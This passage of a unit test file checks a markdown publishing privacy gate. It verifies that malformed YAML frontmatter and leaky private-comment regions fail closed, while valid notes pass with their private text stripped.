			// 71A1P1-1: valid same-column sequence under nested map followed by sibling key stays allowed
			expect(
				evaluatePrivacyGate('n.md', '---\nfoo:\n  tags:\n  - x\n  - y\n  name: z\npublish: true\n---\nbody', pubGate)
					.allowed,
			).toBe(true);

			// 71A1P1-2 & 71A1P1-3: tag/anchor-only nested nodes, tagged block scalars, and explicit `: value` with tags/compact maps stay allowed
			for (const raw of [
				'---\nitems:\n  - &d\n    name: x\npublish: true\n---\nbody',
				'---\nitems:\n  - !!str |\n    note: hello\npublish: true\n---\nbody',
				'---\nfoo:\n  !!map\n  a: b\npublish: true\n---\nbody',
				'---\nfoo:\n  ? k\n  : &a\n    x: y\npublish: true\n---\nbody',
				'---\nfoo:\n  ? k\n  : a: b\n    c: d\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, pubGate).allowed).toBe(true);
			}

			// 71A1P1-4, 71A1P1-5 & 71A1P1-6: inconsistent nested dedent, stale allowsSameColSeq, and bare scalar at seq col fail closed
			for (const raw of [
				'---\nfoo:\n  a:\n    b: 1\n   private: true\n---\nbody',
				'---\nfoo:\n  a:\n    b: 1\n  - y\n---\nbody',
				'---\nfoo:\n  - a\n  stray\n---\nbody',
				'---\ntags:\n- a\n-\u00A0b\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, gate).allowed).toBe(false);
			}

			// 71A1P1-7: linear-time trailing-whitespace trimming on large space run
			const longSpaceVal = `---\ntitle: a${' '.repeat(40000)}b\npublish: true\n---\nbody`;
			const t0Space = Date.now();
			expect(evaluatePrivacyGate('n.md', longSpaceVal, pubGate).allowed).toBe(true);
			expect(Date.now() - t0Space).toBeLessThan(1500);

			// 71A1P3-1..7: Setext with reopened/prior-text/dropped chunks, synthetic indented code, private-stack & footnote marker guards, non-1 ordered non-para leaves, and survived source containers
			const tail71 = [
				'<span>',
				'x <!-- /gitweave:private --> y',
				'`<!-- gitweave:private -->` KEY `<!-- /gitweave:private -->`',
			];
			expect(
				evaluatePrivacyGate(
					'n.md',
					['<!-- gitweave:private -->', 'a <!-- /gitweave:private --> b <!-- gitweave:private -->', '===', ...tail71].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['<!-- gitweave:private -->', 'secret', '    ~~~', '    ~~~', '===', ...tail71].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', ['text <!-- gitweave:private -->', '[a]: /u', '===', ...tail71].join('\n'), gate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', ['<!-- gitweave:private -->', '    code', ...tail71].join('\n'), gate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'-   a',
						'',
						'    <!-- /gitweave:private --> `<!-- gitweave:private -->` KEY `<!-- /gitweave:private -->`',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'[^1]: <!-- gitweave:private -->s<!-- /gitweave:private --> `<!-- gitweave:private -->` KEY `<!-- /gitweave:private -->`',
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', ['<!-- gitweave:private -->', '- foo', '2. # H', ...tail71].join('\n'), gate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'-   a <!-- /gitweave:private -->',
						'',
						'    <!-- gitweave:private -->s<!-- /gitweave:private --> `<!-- gitweave:private -->` KEY `<!-- /gitweave:private -->`',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);

			// 72A1P1-1..4: tag-only at collection col, compact nested quoted key, nested `: `/`- ` plain value, and plain scalar after comment
			for (const raw of [
				'---\npublish: true\nmeta:\n  a: 1\n  !!str\n  b: 2\n---\nbody',
				'---\npublish: true\nmeta:\n  - "a":b\n---\nbody',
				'---\npublish: true\nmeta:\n  title: Foo: Bar\n---\nbody',
				'---\npublish: true\nmeta:\n  tags: - x\n---\nbody',
				'---\npublish: true\nmeta:\n  a: x # note\n    y\n---\nbody',
				'---\npublish: true\nmeta:\n  a: x\n  # comment\n    y\n---\nbody',
				'---\npublish: true\ntitle: x # note\n  y\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', raw, pubGate).allowed).toBe(false);
			}
			// Root `title: Foo: Bar` remains allowed for Obsidian user compatibility
			expect(evaluatePrivacyGate('n.md', '---\npublish: true\ntitle: Foo: Bar\n---\nbody', pubGate).allowed).toBe(true);

			// 72A1P3-1..8: privateParaLines Setext tracking & unified survived source containers
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'',
						'bar <!-- /gitweave:private --><!-- gitweave:private -->',
						'[a]: /url',
						'===',
						'<b>',
						'z <!-- /gitweave:private -->',
						'```',
						'<!-- gitweave:private -->',
						'SECRET',
						'<!-- /gitweave:private -->',
						'```',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['<!-- gitweave:private -->', '', ' [a]: /url', '===', '    x ` y', 'z <!-- /gitweave:private --> ` TAIL'].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'a | b <!-- gitweave:private -->',
						'--- | ---',
						'# h',
						'[r]: /url',
						'===',
						'    x ` y',
						'z <!-- /gitweave:private --> ` TAIL',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'[a]: /url "t <!-- gitweave:private -->',
						'u"',
						'===',
						'    x ` y',
						'z <!-- /gitweave:private --> ` TAIL',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'',
						'1. foo',
						'2. [a]: /url',
						'   ===',
						'       x ` y',
						'   z <!-- /gitweave:private --> ` TAIL',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'- secret',
						'  <!-- /gitweave:private -->',
						'  <!-- gitweave:private -->',
						'',
						'    a ` b',
						'  z <!-- /gitweave:private --> ` TAIL',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'-   a <!-- /gitweave:private -->',
						'',
						'    - <!-- gitweave:private -->s<!-- /gitweave:private --> `<!-- gitweave:private -->` KEY `<!-- /gitweave:private -->`',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'<!-- gitweave:private -->',
						'- secret',
						'  x <!-- /gitweave:private --> foo',
						'bar',
						'  <!-- gitweave:private -->',
						'',
						'    a ` b',
						'  z <!-- /gitweave:private --> ` TAIL',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			// 72A1P3-8: stale survived frames are overwritten on close so valid indented block after exited list stays allowed
			const validClearedSourceContainer = [
				'<!-- gitweave:private -->',
				'- secret',
				'  <!-- /gitweave:private --><!-- gitweave:private -->',
				'',
				'text',
				'<!-- /gitweave:private -->',
				'',
				'    <!-- gitweave:private -->x<!-- /gitweave:private -->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', validClearedSourceContainer, gate).allowed).toBe(true);

			// Round 73A1 Part 1 (73A1P1-1..6) YAML 1.2 strictness regressions + valid controls
			// 73A1P1-1: inline `#` comment on a root plain-scalar continuation line closes the scalar
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: foo\n  bar # note\n  baz\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: foo\n  bar # note\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			// 73A1P1-2: root & nested block scalars enforce contentCol and close on comments below contentCol
			expect(
				evaluatePrivacyGate('n.md', '---\ndesc: |\n    foo\n  bar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ndesc: |\n  foo\n# note\n  bar\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nmeta:\n  desc: |\n      foo\n    bar\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nmeta:\n  desc: |\n    foo\n  # note\n    bar\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ndesc: |2\n  foo\n bar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			// Controls for 73A1P1-2: `#` comment inside block scalar at/above contentCol and trailing comment at col 0 before next root key
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nscript: |\n  # inside literal scalar\n  echo ok\n# trailing comment\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\ndesc: |2\n    leading two spaces preserved\n  base line\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);
			// 73A1P1-3: plain scalars & root/nested keys reject forbidden leading YAML indicators
			for (const badYaml of [
				'---\nowner: @alice\npublish: true\n---\nbody',
				'---\ntitle: - foo\npublish: true\n---\nbody',
				'---\ntitle: ? foo\npublish: true\n---\nbody',
				'---\ndesc: |text\npublish: true\n---\nbody',
				'---\nmeta:\n  lead: @alice\npublish: true\n---\nbody',
				'---\nmeta:\n  a: |text\npublish: true\n---\nbody',
				'---\nmeta:\n  a: !!str - b\npublish: true\n---\nbody',
				'---\nitems:\n  - %x\npublish: true\n---\nbody',
				'---\n@foo: bar\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badYaml, publishGate).allowed).toBe(false);
			}
			// Controls for 73A1P1-3: root `title: Foo: Bar` and negative numbers `-1` remain valid
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: Foo: Bar\noffset: -1\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// 73A1P1-4: quoted root keys require whitespace or EOL after colon
			expect(
				evaluatePrivacyGate('n.md', '---\n"title":foo\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', "---\n'title':foo\npublish: true\n---\nbody", publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n"private":false\n---\nbody', gate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n"title": foo\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			// 73A1P1-5: tabs are forbidden as structural indentation
			expect(
				evaluatePrivacyGate('n.md', '---\nmeta:\n    a: 1\n\tb: 2\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n\tpublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: foo\n\tbar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			// Control for 73A1P1-5: tab after required space indentation on plain scalar continuation or inside block scalar content is valid
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: foo\n \tbar\ndesc: |\n  \tindented\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// 73A1P1-6: flow collections reject adjacent entries without commas (including after inline or full-line comments)
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: ["a" "b"]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [[1] [2]]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [a # note\n  b]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [\n  a\n  # note\n  b\n]\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(false);
			// Controls for 73A1P1-6: apostrophe in plain flow scalar, comma before comment, and comment before comma remain valid
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\ntags: [it\'s fine, a, # note\n  b]\nother: [x # note\n  , y]\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);

			// Round 73A1 Part 3 (73A1P3-1..5) source-paragraph & footnote Setext / inner-fence leak regressions
			// 73A1P3-1: opener preserves source paragraph lines from earlier closed private region (normal & 4-space lazy)
			expect(
				evaluatePrivacyGate(
					'n.md',
					['%%private', 'secret', '%%', '[a]: x%%private', '===', '2. ```', '', '   %%', '   more secret'].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'%%private',
						'secret',
						'%%',
						'    [a]: x%%private',
						'===',
						'2. ```',
						'',
						'   %%',
						'   more secret',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			// 73A1P3-2: close and reopen on one line records current line in both `inOuterParagraph` and blank-before-close branches
			expect(
				evaluatePrivacyGate(
					'n.md',
					['[a]: x%%private', 'z %% %%private', '===', '2. ```', '', '   %%', '   more secret'].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					['%%private', '', '[a]: b', '%% foo %%private', '===', '2. ```', '', '   %%', '   more secret'].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			// 73A1P3-3: unstripped source line prevents stripped output `[a]: x` from hiding Setext heading
			expect(
				evaluatePrivacyGate(
					'n.md',
					['[a]: x%%private hi there%%', '[b]: y%%private', '===', '2. ```', '', '   %%', '   more secret'].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			// 73A1P3-4: Setext heading, GFM table delimiter/rows, and HTML block bodies clear sourceContainerParaOpen
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'- foo %%private x%%',
						'  ===',
						'      code %%private',
						'  2. ```',
						'',
						'     %%',
						'     more secret',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'a %%private x%% | b',
						'--- | ---',
						'    code %%private',
						'2. ```',
						'',
						'   %%',
						'   more secret',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					[
						'- foo %%private x%%',
						'  <!-- c',
						'  text -->',
						'      code %%private',
						'  2. ```',
						'',
						'     %%',
						'     more secret',
					].join('\n'),
					gate,
				).allowed,
			).toBe(false);
			// 73A1P3-5: first line of a private footnote paragraph strips `[^id]:` label before link-ref-def check
			expect(
				evaluatePrivacyGate(
					'n.md',
					['%%private', '[^1]: [a]: b', '    ===', '    2. ```', '       ```', '       %%', '       more secret'].join(
						'\n',
					),
					gate,
				).allowed,
			).toBe(false);
			// Control for 73A1P3: valid private note after Setext heading and normal paragraph remains allowed
			const validAfterSetext = ['Heading', '===', '', '%%private', 'secret note', '%%', '', 'Public body'].join('\n');
			const validAfterSetextRes = evaluatePrivacyGate('n.md', validAfterSetext, gate);
			expect(validAfterSetextRes.allowed).toBe(true);
			expect(validAfterSetextRes.strippedBlockCount).toBe(1);
			expect(validAfterSetextRes.transformedContent).not.toContain('secret note');

			// Round 74A1 Part 1 (F1..F9) YAML 1.2 strictness regressions + valid controls
			// F1: second `:` in one flow entry rejected
			for (const badColonFlow of [
				'---\nmeta: {a: 1 b: 2}\npublish: true\n---\nbody',
				'---\nmeta: {a: b: c}\npublish: true\n---\nbody',
				'---\npublish: true\nmeta: {a: 1\n  b: 2}\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badColonFlow, publishGate).allowed).toBe(false);
			}
			// F2: valid `{a:[1, 2]}` and `{url: https://example.com}` accepted
			expect(
				evaluatePrivacyGate('n.md', '---\nmeta: {a:[1, 2], url: https://example.com}\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// F3: empty flow entries and forbidden plain indicators inside flow rejected; `[a, ]` & `{a: , b: 1}` accepted
			for (const badFlowEntry of [
				'---\ntags: [a,, b]\npublish: true\n---\nbody',
				'---\ntags: [, a]\npublish: true\n---\nbody',
				'---\ntags: [@home, @work]\npublish: true\n---\nbody',
				'---\ntags: [`x`]\npublish: true\n---\nbody',
				'---\ntags: [%a]\npublish: true\n---\nbody',
				'---\ntags: [|x]\npublish: true\n---\nbody',
				'---\ntags: [>x]\npublish: true\n---\nbody',
				'---\ntags: [-]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badFlowEntry, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [a, -1, ]\nmeta: {a: , b: 1}\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// F4 & F9: tab indentation on quote/flow continuations and multi-closer parent-col `]]` rejected; single closer & `\t]` allowed
			for (const badCont of [
				'---\ntitle: "foo\n\tbar"\npublish: true\n---\nbody',
				'---\ntags: [a,\n\tb]\npublish: true\n---\nbody',
				'---\ntags: [[a\n]]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badCont, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [\n  a\n]\nother: [x,\n\t]\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// F5: tab after `-`/`?`/`:` rejected for compact collections while `-\tfoo` scalar stays accepted
			expect(
				evaluatePrivacyGate('n.md', '---\nitems:\n  -\ta: b\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nitems:\n  -\t- a\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nitems:\n  -\tfoo\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);
			// F6: NBSP cannot act as YAML blank, comment separator, or key-value separator
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\n  \u00A0# draft\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntitle: foo\n  bar\u00A0# key: val\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npublish: true\ntitle:\u00A0x\n---\nbody', publishGate).allowed,
			).toBe(false);
			// F7: invalid alias/anchor syntax rejected; valid aliases accepted and closed
			for (const badAliasOrAnchor of [
				'---\ntitle: *a b\npublish: true\n---\nbody',
				'---\nmeta:\n  x: *a b\npublish: true\n---\nbody',
				'---\nmeta:\n  x: & foo\npublish: true\n---\nbody',
				'---\ntags: [*a b]\npublish: true\n---\nbody',
				'---\ntags: [& a]\npublish: true\n---\nbody',
				'---\nbase: &a hi\nref: *a\n  cont\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badAliasOrAnchor, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\nbase: &a hi\nref: *a\ntags: [*a, *a]\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);
			// F8: full-line `#` comment closes a root scalar under an empty key `""`
			expect(
				evaluatePrivacyGate('n.md', '---\n"": foo\n# c\n  bar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);

			// Round 74A1 Part 3 (74A1P3-1..2): line-leading HTML close & synthetic-opener source tracker checks
			const lineLeadingHtmlCloseLeak = [
				'intro <!-- gitweave:private -->',
				'x',
				'<!-- /gitweave:private -->',
				'2. item',
				'   more <!-- gitweave:private -->',
				'     ~~~',
				'',
				'   <!-- /gitweave:private -->',
				'   SECRET',
				'   SECRET2 <!-- gitweave:private -->',
				'     ~~~',
				'',
				'   <!-- /gitweave:private -->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', lineLeadingHtmlCloseLeak, gate).allowed).toBe(false);

			const syntheticOpenerTailLeak = [
				'<!-- gitweave:private -->x<!-- /gitweave:private --> tail',
				'2. item',
				'   more <!-- gitweave:private -->',
				'   q',
				'     ~~~',
				'',
				'   <!-- /gitweave:private -->',
				'   SECRET',
				'   SECRET2 <!-- gitweave:private -->',
				'     ~~~',
				'',
				'   <!-- /gitweave:private -->',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', syntheticOpenerTailLeak, gate).allowed).toBe(false);

			// Control for 74A1P3-2 side-effect fix: synthetic flag clears on normal public line so later `2. ok` in private block stays allowed
			const validClearedSyntheticTail = [
				'<!-- gitweave:private -->x<!-- /gitweave:private --> tail',
				'normal public line',
				'',
				'<!-- gitweave:private -->',
				'normal private line',
				'2. ok',
				'<!-- /gitweave:private -->',
			].join('\n');
			const validClearedSynRes = evaluatePrivacyGate('n.md', validClearedSyntheticTail, gate);
			expect(validClearedSynRes.allowed).toBe(true);
			expect(validClearedSynRes.strippedBlockCount).toBe(2);
			expect(validClearedSynRes.transformedContent).not.toContain('normal private line');

			// Round 75A1 Part 1 (R1..R7): linear YAML properties, flow `#`/escapes/keys, JSON NBSP, nested keys, and alias property limits
			// R1: strictly O(N) on 200 repeated verbatim tags `!<a>`
			const tVerbatimStart = Date.now();
			const repeatedVerbatimYaml = `---\ntitle: ${'!<a> '.repeat(200)}x\npublish: true\n---\nbody`;
			expect(evaluatePrivacyGate('n.md', repeatedVerbatimYaml, publishGate).allowed).toBe(false);
			expect(Date.now() - tVerbatimStart).toBeLessThan(100);

			// R2: flow plain scalars cannot start with `#`; mid-scalar `#` remains valid
			for (const badHashFlow of [
				'---\ntags: [#foo]\npublish: true\n---\nbody',
				'---\ntags: [a,#b]\npublish: true\n---\nbody',
				'---\nmeta: {"a":#b}\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badHashFlow, publishGate).allowed).toBe(false);
			}
			expect(evaluatePrivacyGate('n.md', '---\ntags: [foo#bar]\npublish: true\n---\nbody', publishGate).allowed).toBe(true);

			// R3: JSON frontmatter pre-check does not strip leading NBSP
			expect(evaluatePrivacyGate('n.md', '---\n\u00A0{"publish": true}\n---\nbody', publishGate).allowed).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\n\u00A0# note\n{"publish": true}\n---\nbody', publishGate).allowed,
			).toBe(false);

			// R4: nested mapping keys enforce anchor, tag, and `-`/`?` indicator checks
			for (const badNestedKey of [
				'---\nx:\n  & a: b\npublish: true\n---\nbody',
				'---\nx:\n  !foo[y: z\npublish: true\n---\nbody',
				'---\nx:\n  - !!str - a: b\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badNestedKey, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\nx:\n  !!str foo: bar\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// R5: repeated tags/anchors and properties on aliases are rejected; one tag + one anchor stays valid
			for (const badProps of [
				'---\nbase: &b hi\nx: &a *b\npublish: true\n---\nbody',
				'---\nx: &a &b foo\npublish: true\n---\nbody',
				'---\nx: !!str !!int 5\npublish: true\n---\nbody',
				'---\nbase: &b hi\ntags: [&a *b]\npublish: true\n---\nbody',
				'---\ntags: [&a &b c]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badProps, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\nx: &a !!str foo\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// R6: invalid double-quoted YAML escapes rejected; valid escapes accepted
			expect(
				evaluatePrivacyGate('n.md', '---\npath: "C:\\projects"\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npath: "\\x1G"\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\npath: "C:\\\\projects\\n\\u0041"\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);

			// R7: duplicate/post-tag `?` and multiline implicit flow-sequence keys rejected; single-line and explicit `?` accepted
			for (const badFlowQ of [
				'---\nmeta: {? ? a: b}\npublish: true\n---\nbody',
				'---\nmeta: {!!str ? a: b}\npublish: true\n---\nbody',
				'---\ntags: [a\n  : b]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badFlowQ, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [\n  a: b\n]\nother: [? a\n  : b]\npublish: true\n---\nbody', publishGate)
					.allowed,
			).toBe(true);

			// Round 75A1 Part 3b (75A1P3b-1): wide list/footnote HTML close with tail uses live private container indent
			const validWideListCloseTail = [
				'-   item',
				'',
				'    <!-- gitweave:private -->',
				'    secret',
				'    <!-- /gitweave:private --> tail',
				'    more',
			].join('\n');
			const validWideListCloseRes = evaluatePrivacyGate('n.md', validWideListCloseTail, gate);
			expect(validWideListCloseRes.allowed).toBe(true);
			expect(validWideListCloseRes.strippedBlockCount).toBe(1);
			expect(validWideListCloseRes.transformedContent).not.toContain('secret');

			const ambiguousWideListCloseTail = [
				'-   item',
				'',
				'    <!-- gitweave:private -->',
				'    secret',
				'    <!-- /gitweave:private --> tail',
				'        more',
			].join('\n');
			expect(evaluatePrivacyGate('n.md', ambiguousWideListCloseTail, gate).allowed).toBe(false);

			// Round 76A1 Part 1 (76A1P1-1..5) YAML 1.2 strictness regressions + valid controls
			// 76A1P1-1: multiline collection used as implicit flow-sequence key rejected; explicit `?` and flow-map controls allowed
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [[a,\n  b]: c]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [{a: 1,\n  b: 2}: c]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\ntags: [? [a,\n  b]: c]\nmeta: {[a,\n  b]: c}\nsingle: [\n  [a, b]: c\n]\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);

			// 76A1P1-2: colon inside anchor/tag token is not treated as nested mapping key separator
			expect(
				evaluatePrivacyGate('n.md', '---\nx:\n  &a: b\n  &c: d\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nx:\n  &a: b\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// 76A1P1-3: block node properties carry across newlines (rejecting duplicates/alias props, allowing key/collection combos)
			for (const badCrossLineProps of [
				'---\nx: &a\n  &b foo\npublish: true\n---\nbody',
				'---\nx: !!str\n  !!int 5\npublish: true\n---\nbody',
				'---\nbase: &b hi\nx: &a\n  *b\npublish: true\n---\nbody',
				'---\nx:\n  &a\n  &b\n  c: d\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badCrossLineProps, publishGate).allowed).toBe(false);
			}
			for (const validCrossLineProps of [
				'---\nx: &a\n  &b c: d\npublish: true\n---\nbody',
				'---\nx: &a\n  !!map\n  c: d\npublish: true\n---\nbody',
				'---\nx: &a\n  - &b item\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', validCrossLineProps, publishGate).allowed).toBe(true);
			}

			// 76A1P1-4: flow properties directly followed by `[` or `{` without whitespace rejected; `[!a, b]` & `[&a]` allowed
			for (const badFlowProp of [
				'---\ntags: [&a[b]]\npublish: true\n---\nbody',
				'---\nmeta: {k: !foo{a: b}}\npublish: true\n---\nbody',
				'---\ntags: [!<x>[b]]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badFlowProp, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [!a, b]\nother: [&a]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// 76A1P1-5: adjacent `:value` after alias or comment-ended plain key rejected; `{"a":b}`, `{*a : b}`, `{a #c\n  : b}` allowed
			expect(
				evaluatePrivacyGate('n.md', '---\nbase: &a k\nmeta: {*a :b}\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\nmeta: {a #c\n  :b}\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate(
					'n.md',
					'---\nbase: &a k\nm1: {"a":b}\nm2: {*a : b}\nm3: {a #c\n  : b}\npublish: true\n---\nbody',
					publishGate,
				).allowed,
			).toBe(true);

			// Round 77A1 regressions + controls
			// R77A1P1-1: comma inside nested flow collection does not erase `crossedLine` for parent implicit-key check
			for (const badMultiCommaKey of [
				'---\ntags: [[a,\n  b, c]: d]\npublish: true\n---\nbody',
				'---\ntags: [[a\n  , b]: c]\npublish: true\n---\nbody',
				'---\ntags: [[{x: 1,\n  y: 2, z: 3}]: d]\npublish: true\n---\nbody',
			]) {
				expect(evaluatePrivacyGate('n.md', badMultiCommaKey, publishGate).allowed).toBe(false);
			}
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [[a,\n  b], [c]: d]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

			// R77A1P1-2: verbatim tag directly followed by `{` without whitespace rejected; spaced form allowed
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [!<a>{x: 1}]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(false);
			expect(
				evaluatePrivacyGate('n.md', '---\ntags: [!<a> {x: 1}]\npublish: true\n---\nbody', publishGate).allowed,
			).toBe(true);

